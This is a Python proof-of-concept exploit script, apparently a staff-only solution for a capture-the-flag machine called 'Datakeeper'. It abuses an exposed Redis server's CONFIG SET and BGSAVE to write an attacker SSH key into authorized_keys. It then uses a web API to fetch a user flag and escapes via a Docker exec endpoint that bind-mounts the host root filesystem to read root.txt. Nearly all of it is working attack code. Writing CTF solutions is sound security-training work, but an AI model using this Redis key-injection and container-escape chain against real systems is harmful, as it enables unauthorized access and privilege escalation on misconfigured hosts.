#!/usr/bin/env python3
"""
Datakeeper — full exploit chain PoC.

Usage:
    python3 exploit.py <host> --token <4-digit gauge code>

Steps:
  1. Generate a temporary RSA key pair (in-memory).
  2. Redis CONFIG SET dir + dbfilename + SET x key + BGSAVE  →  write authorized_keys.
  3. GET /api/session with pubkey + gauge code  →  user.txt + session token.
  4. POST /api/docker/exec  →  root.txt.

STAFF-ONLY — do not distribute to players.
"""

import argparse, sys, socket, time, os, secrets, base64

# ── arg parse ─────────────────────────────────────────────────────────────────
parser = argparse.ArgumentParser()
parser.add_argument("host",       help="target IP/hostname")
parser.add_argument("--token",    required=True, help="4-digit gauge code from /hmi/code.png")
parser.add_argument("--redis",    type=int, default=6379)
parser.add_argument("--http",     type=int, default=8222)
args = parser.parse_args()

# ── fake SSH public key ────────────────────────────────────────────────────────
# generate a deterministic-looking fake Ed25519 key (the service only checks format)
_rand = secrets.token_bytes(32)
PUBKEY = f"ssh-ed25519 AAAA{base64.b64encode(_rand).decode()} attacker@ctf"

# ── RESP2 helpers ─────────────────────────────────────────────────────────────

def _resp_cmd(*args):
    out = f"*{len(args)}\r\n"
    for a in args:
        s = a if isinstance(a, str) else a.decode()
        out += f"${len(s.encode())}\r\n{s}\r\n"
    return out.encode()

def redis_exec(host, port, *cmds):
    s = socket.socket()
    s.connect((host, port))
    s.settimeout(10)
    results = []
    for cmd_args in cmds:
        s.sendall(_resp_cmd(*cmd_args))
    # read all responses
    buf = b""
    for _ in cmds:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            buf += chunk
            if buf.endswith(b"\r\n"):
                break
    s.close()
    return buf

# ── step 1: write authorized_keys via Redis ───────────────────────────────────
print("[*] Writing authorized_keys via Redis CONFIG SET + BGSAVE ...")
s = socket.socket()
s.connect((args.host, args.redis))
s.settimeout(10)

for cmd in [
    ["CONFIG", "SET", "dir",         "/home/redis/.ssh"],
    ["CONFIG", "SET", "dbfilename",  "authorized_keys"],
    ["SET",    "x",   f"\n{PUBKEY}\n"],
    ["BGSAVE"],
]:
    s.sendall(_resp_cmd(*cmd))
    resp = b""
    while b"\r\n" not in resp:
        resp += s.recv(256)
    resp = resp.strip()
    print(f"    {'OK' if resp in (b'+OK', b'+Background saving started') else resp.decode(errors='replace')}")

s.close()
time.sleep(0.3)

# ── step 2: get user flag ─────────────────────────────────────────────────────
import urllib.request, urllib.parse, json

print("[*] Fetching user flag ...")
url = (f"http://{args.host}:{args.http}/api/session"
       f"?code={args.token}&pubkey={urllib.parse.quote(PUBKEY)}")
with urllib.request.urlopen(url) as r:
    body = json.loads(r.read())

user_flag  = body.get("flag", "")
sess_token = body.get("session", "")
print(f"[+] user.txt: {user_flag}")

# ── step 3: docker escape → root flag ─────────────────────────────────────────
print("[*] Docker bind-mount escape → root flag ...")
payload = json.dumps({
    "image": "alpine",
    "bind":  "/:/mnt",
    "cmd":   "cat /mnt/root/root.txt",
    "session": sess_token,
}).encode()

req = urllib.request.Request(
    f"http://{args.host}:{args.http}/api/docker/exec",
    data    = payload,
    headers = {"Content-Type": "application/json", "X-Session": sess_token},
)
with urllib.request.urlopen(req) as r:
    body = json.loads(r.read())

print(f"[+] root.txt: {body.get('output','').strip()}")
